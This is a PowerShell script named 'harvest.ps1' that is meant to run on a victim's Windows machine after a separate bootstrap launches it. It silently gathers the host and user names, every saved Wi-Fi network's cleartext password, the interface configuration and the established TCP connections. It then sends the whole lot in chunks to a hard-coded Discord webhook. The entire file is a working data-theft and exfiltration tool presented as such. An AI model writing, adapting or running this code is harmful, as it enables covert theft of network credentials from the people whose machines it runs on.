# harvest.ps1 — runs on the target after the bootstrap launches it
$ErrorActionPreference = 'SilentlyContinue'
$hook = 'https://discord.com/api/webhooks/1578183978379382897/lUhW7J86IHuPeoIjouUW1ZqV8RE-ZwZJnaGO-lUkAj9xfc81jFeLPl550s1tfXPl5t6i'   # FILL

function Send-Chunk([string]$t) {
  if ([string]::IsNullOrEmpty($t)) { return }
  while ($t.Length -gt 1900) {
    $b = @{ content = $t.Substring(0,1900) } | ConvertTo-Json -Compress
    Invoke-RestMethod -Uri $hook -Method Post -Body $b -ContentType 'application/json' | Out-Null
    $t = $t.Substring(1900)
    Start-Sleep -Milliseconds 400     # Discord rate limit 5/2s per webhook
  }
  if ($t) {
    $b = @{ content = $t } | ConvertTo-Json -Compress
    Invoke-RestMethod -Uri $hook -Method Post -Body $b -ContentType 'application/json' | Out-Null
  }
}

$sb = New-Object System.Text.StringBuilder
[void]$sb.AppendLine(('=== {0} / {1} / {2}' -f $env:COMPUTERNAME, $env:USERNAME, $env:USERDOMAIN))

foreach ($line in (netsh wlan show profiles)) {
  if ($line -match 'All User Profile\s*:\s*(.+)$') {
    $ssid = $matches[1].Trim()
    $key  = ''
    foreach ($d in (netsh wlan show profile ('name=' + $ssid) key=clear)) {
      if ($d -match 'Key Content\s*:\s*(.+)$') { $key = $matches[1].Trim() }
    }
    [void]$sb.AppendLine(('WIFI  {0}  ::  {1}' -f $ssid, $key))
  }
}
[void]$sb.AppendLine('--- interfaces ---')
ipconfig /all | ForEach-Object { if ($_ -match '\S') { [void]$sb.AppendLine($_.TrimEnd()) } }
[void]$sb.AppendLine('--- established tcp ---')
netstat -n -p tcp | Select-String 'ESTABLISHED' | ForEach-Object { [void]$sb.AppendLine($_.Line.Trim()) }

Send-Chunk $sb.ToString()
